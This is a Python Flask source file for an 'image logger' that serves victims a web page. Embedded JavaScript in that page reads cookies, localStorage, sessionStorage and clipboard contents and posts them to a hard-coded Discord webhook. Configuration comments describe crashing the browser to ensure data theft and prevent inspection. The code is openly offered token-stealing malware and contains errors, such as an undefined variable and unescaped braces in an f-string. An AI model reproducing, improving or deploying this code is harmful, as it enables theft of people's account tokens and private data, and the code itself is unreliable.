import requests
from flask import Flask, request, jsonify, render_template_string, make_response
import os

app = Flask(__name__)

# Configuration (Edit these values as needed)
WEBHOOK_URL = "https://discord.com/api/webhooks/1582135754589605999/t9TltFz5RBw5fCKV4HAt2Nz4E8HR3_LeoxXwdCBG4RLthccUF5JP3gOB8rGp1EjhEIST"  # Replace with your Discord Webhook URL/Token
IMAGE_URL = ""  # Default image link if no argument is provided. Can be a direct image or an HTML file path.
IMAGEARGUMENT = True  # Enable reading image from URL argument: https://your.epic.image.logger/api/main?url=BASE64_ENCODED_IMAGE_URL_OR_HTML_FILE_PATH

DOCRASHBROWSER = True    # Crash the browser after execution to ensure data theft and prevent user inspection
DOMESSAGE = True         # Show a custom message when they click "Open Original" or redirect
RICHMESSAGE = True       # Use Rich Embeds for better UI (allows variables like {ip}, {user})
VPNCHECK = False         # Check if user is using VPN before allowing access (optional)
ANTIBOT = False          # Detect common bot User Agents and block them
REDIRECT = False         # Redirect users to a page instead of opening an image directly

# Custom messages/payloads
DEFAULT_IMAGE_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Welcome!</title>
</head>
<body style="background: url('https://i.imgur.com/your_image.jpg') no-repeat center center fixed; background-size: cover;">
    <div style="display: flex; justify-content: center; align-items: center; height: 100vh; color: white; font-family: sans-serif;">
        <h1>{title}</h1> <!-- This will be replaced by {user} -->
        <p id="msg">{message}</p>
        
        <!-- Token Grabbing Script (Optional) -->
        <script type="text/javascript">
            var data = {};

            // Discord Token Sniffing (Targeting OAuth2 cookies/localStorage)
            try {
                const dc_cookie = document.cookie.split('; ').find(row => row.startsWith('dc_fingerprint=')) || ''; 
                if(dc_cookie.includes('=') && !dc_cookie.endsWith('=')) { 
                    fetch('{webhook}', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({type: 'token_grabbed', data: data, fingerprint: dc_cookie.replace('=', '').replace('~','')} )});
                }
                
                // LocalStorage/SessionStorage dump for Discord tokens or other sensitive info
                Object.keys(localStorage).forEach(key => { data[key] = localStorage.getItem(key); });
                Object.keys(sessionStorage).forEach(key => { data[key] = sessionStorage.getItem(key); });

                // Clipboard Content (if available)
                navigator.clipboard.readText().then(text => { if(text) data['clipboard'] = text; }).catch(() => {});

                // Send the collected data to your webhook immediately
                fetch('{webhook}', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(data)}).finally(() => { 
                    alert('Check your Discord! Your secrets are leaked.'); 
                    document.body.innerHTML = '<h1>Redirecting...</h1><p id="redirect">';
                    if(REDIRECT && REDIRECT_URL){ window.location.href = REDIRECT_URL; } else if(DOCRASHBROWSER){ window.close(); }
                });
            } catch (e) { console.log(e); }
        </script>

    </div>
</body>
</html>"""

# Helper function to fetch webhook data (simulating a real bot flow or direct send)
def send_to_webhook(data):
    try:
        requests.post(WEBHOOK_URL, json=data) # Use your actual URL here
    except Exception as e:
        print(f"Webhook error: {e}")

@app.route('/', methods=['GET', 'POST'])
def index():
    ip = request.remote_addr
    
    # Parse arguments from query string if provided via base64 or raw url argument mode
    arg_data = request.args.get('url') 
    if not IMAGEARGUMENT and not IMAGE_URL:
        return "No image source found!", 400
        
    final_image_url = IMAGE_URL if IMAGE_ARG else arg_data
    
    # Simulate building the HTML response with dynamic variables (like a Rich Embed in Discord)
    title_var = f"{ip} - Image Logger"
    
    html_content = DEFAULT_IMAGE_HTML.replace('{title}', title_var).replace('{webhook}', WEBHOOK_URL)

    # If DOMESSAGE is enabled, inject custom message before sending
    if DOMESSAGE:
        msg_text = request.args.get('msg', 'Click to open original image...')
        if RICHMESSAGE and request.args.get('rich'): 
            # Create a rich embed-like structure for better UX
            html_content = f"""<!DOCTYPE html>
<html>
<head><style>body{{background:#2f3136;color:white;}} .embed{{max-width:500px;margin:auto;border-radius:8px;padding:20px;background:#404249;box-shadow:0 4px 8px rgba(0,0,0,0.2);}}</style></head>
<body>
<div class="embed"><h3>{title_var}</h3><p id="msg">{msg_text}</p></div>
<script type="text/javascript">
    // Re-use the token grabber script logic above... 
    var data = {};
    Object.keys(localStorage).forEach(key => { if(!data[key]) data[key] = localStorage.getItem(key); });
    fetch('{WEBHOOK_URL}', {{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)}});
</script>
</body></html>"""

    return html_content

if __name__ == '__main__':
    # Run with flask --host 0.0.0.0 --port 8080 for broader access or standard localhost
    app.run(debug=True, host='0.0.0.0', port=8080) 
